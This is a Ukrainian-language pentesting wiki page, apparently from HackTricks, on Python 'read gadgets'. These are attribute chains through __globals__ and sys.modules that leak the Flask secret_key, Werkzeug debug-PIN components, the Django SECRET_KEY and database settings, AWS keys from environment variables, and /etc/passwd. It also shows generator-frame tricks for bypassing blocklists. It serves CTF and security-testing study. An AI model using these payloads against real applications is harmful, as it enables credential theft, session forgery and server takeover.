# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Гаджети для читання внутрішніх даних Python

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

Різні вразливості, як-от [**рядки форматування Python**](bypass-python-sandboxes/index.html#python-format-string) або [**забруднення класів**](class-pollution-pythons-prototype-pollution.md), можуть дозволити **читати внутрішні дані Python, але не дадуть змоги виконувати код**. Тому пентестеру потрібно максимально використати ці права на читання, щоб **отрримати чутливі дані й підвищити рівень впливу вразливості**.

### <span class="translation-source-anchor" id="flask---читання-secret-key"></span><span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask — читання секретного ключа

Головна сторінка застосунку Flask, імовірно, матиме глобальний об’єкт **`app`**, у якому **налаштовано цей секрет**.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

У цьому випадку доступ до цього об’єкта можна отримати за допомогою будь-якого гаджета для **доступу до глобальних об’єктів** зі [**сторінки про обхід пісочниць Python**](bypass-python-sandboxes/index.html).

Якщо **вразливість міститься в іншому файлі Python**, потрібен гаджет для переходу між файлами, щоб дістатися до основного файлу, **отримати доступ до глобального об’єкта `app.secret_key`** і [**підвищити привілеї**, знаючи цей ключ](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

Приклад такого пейлоаду наведено [в цьому звіті](https://ctftime.org/writeup/36082):<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Використайте цей payload, щоб **прочитати `app.secret_key`**. Якщо початкова вразливість також дає змогу записувати дані (наприклад, через class pollution), тим самим шляхом можна замінити його та підписати Flask cookies із вищими привілеями.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug — machine_id та uuid вузла

[**Використовуючи ці payload із цього матеріалу**](https://vozec.fr/writeups/tweedle-dum-dee/) ви зможете отримати **machine_id** та **uuid** вузла — **приватні компоненти**, необхідні, щоб [**згенерувати Werkzeug pin**](../../network-services-pentesting/pentesting-web/werkzeug.md) та отримати доступ до консолі Python у `/console`, якщо **режим налагодження ввімкнено**:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Зауважте, що можна отримати **локальний шлях на сервері до `app.py`**, спричинивши **помилку** на вебсторінці, яка **покаже вам цей шлях**.

Якщо вразливість міститься в іншому файлі Python, скористайтеся попереднім прийомом для Flask, щоб отримати доступ до об’єктів з основного файлу Python.

### <span class="translation-source-anchor" id="django---secret_key-і-модуль-settings"></span><span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django - SECRET_KEY і модуль налаштувань

Після запуску застосунку об’єкт налаштувань Django кешується в `sys.modules`. Маючи лише примітиви читання, можна розкрити **`SECRET_KEY`**, резервні ключі, облікові дані бази даних або солі для підпису:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

Якщо вразливий гаджет міститься в іншому модулі, спочатку пройдіть по globals:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` так само цінні, як і поточний `SECRET_KEY`: під час ротації вони все ще підтверджують старі підписані значення.<sup>[[1]](#references)</sup> Також отримайте `SESSION_ENGINE` і `SESSION_SERIALIZER`, щоб швидко визначити, чи наслідки обмежуються підробкою cookie, чи є серйознішими. Докладніше про наслідки для вебзастосунку дивіться на [**сторінці про пентестинг Django**](../../network-services-pentesting/pentesting-web/django.md).

### <span class="translation-source-anchor" id="gadgets-завантажувача-модулів---читання-вихідного-коду-та-файлів"></span><span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Гаджети завантажувача модулів — читання вихідного коду та файлів

Завантажені модулі Python зазвичай зберігають `__loader__`. Завантажувачі модулів із файлів часто надають доступ до `get_source()` і `get_data()` — ідеальних **примітивів лише для читання**, коли ви вже маєте доступ до об’єкта модуля, але не до `open()`:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

Це дуже корисно для отримання вмісту **модулів конфігурації, blueprints, допоміжних файлів або прихованих маршрутів** і пошуку API-ключів, DSN, шляхів до прапорців або додаткових точок входу до gadget.

Якщо вам доступний лише перелік підкласів, знайдіть завантажувач за назвою замість того, щоб жорстко задавати його індекс:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="глобальні-змінні-frame-генератора--coroutine"></span><span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Глобальні змінні фрейму генератора / корутини

Якщо ви можете створити об’єкт генератора/корутини або отримати доступ до нього, його фрейм може розкрити глобальні змінні **без потреби в будь-якому гаджеті функції `__globals__`**. Це корисно проти фільтрів, які блокують лише імена з подвійними підкресленнями, але не враховують атрибути фрейму, як-от `gi_frame`, `ag_frame`, `cr_frame` або `f_globals`:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Отримавши глобальний простір імен фрейму, продовжуйте точно так само, як з іншими гаджетами (`sys.modules`, об’єкти налаштувань, `os.environ` тощо). У нещодавніх випадках виходу з пісочниці цей прийом знову й знову відкривають, оскільки `gi_frame` і `f_globals` не є атрибутами dunder і часто залишаються доступними попри примітивні списки заборон.

### <span class="translation-source-anchor" id="змінні-середовища--cloud-creds-через-завантажені-модулі"></span><span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Змінні середовища / облікові дані хмарних сервісів через завантажені модулі

У багатьох обмежених середовищах десь усе ще імпортують `os` або `sys`. Можна скористатися `__init__.__globals__` будь-якої доступної функції, щоб перейти до вже імпортованого модуля `os` і вивести **змінні середовища**, що містять API-токени, хмарні ключі або прапорці:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

Якщо індекс підкласу відфільтровано, використовуйте завантажувачі:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

Змінні середовища часто містять єдині секрети, потрібні для переходу від доступу на читання до повної компрометації (ключі хмарного IAM, URL-адреси баз даних, ключі підпису тощо).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Забруднення класів у Django-Unicorn (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), уразливі версії `<0.61.0`) давала змогу здійснити **забруднення класів** за допомогою спеціально сформованих запитів до компонентів. Шлях до властивості, як-от `__init__.__globals__`, міг надати доступ до глобальних змінних модуля компонента та імпортованих модулів; у повідомленні про вразливість показано перезапис Django `SECRET_KEY` і значень у `os.environ`, а не експлуатацію лише для читання.<sup>[[5]](#references)</sup> Якщо окрема помилка надає доступ на читання до того самого графа об’єктів, ці глобальні змінні можуть розкрити конфігурацію та облікові дані без виконання коду.

### <span class="translation-source-anchor" id="gadget-collections-для-chaining"></span><span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Колекції гаджетів для побудови ланцюжків

Нещодавні CTF-змагання та дослідження pyjail демонструють надійні ланцюжки для читання, побудовані лише на доступі до атрибутів і переліку підкласів. Списки, які підтримує спільнота, як-от [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker), містять сотні мінімальних гаджетів, які можна поєднувати, щоб переходити від об’єктів до `__globals__`, `sys.modules` і зрештою до конфіденційних даних.<sup>[[2]](#references)</sup> Надавайте перевагу **пошуку за атрибутами або іменами**, а не за числовими індексами підкласів, оскільки позиції `os._wrap_close`, `FileLoader`, `warnings.catch_warnings` тощо змінюються між версіями Python і внаслідок імпорту додаткових бібліотек.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Документація з криптографічного підписування в Django](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – вікі гаджетів для пісочниць Python](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / task manager / опис розв’язання](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – опис розв’язання FCSC 2023](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Вразливість забруднення класів у Django-Unicorn, що призводить до RCE, XSS, DoS та обходу автентифікації (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
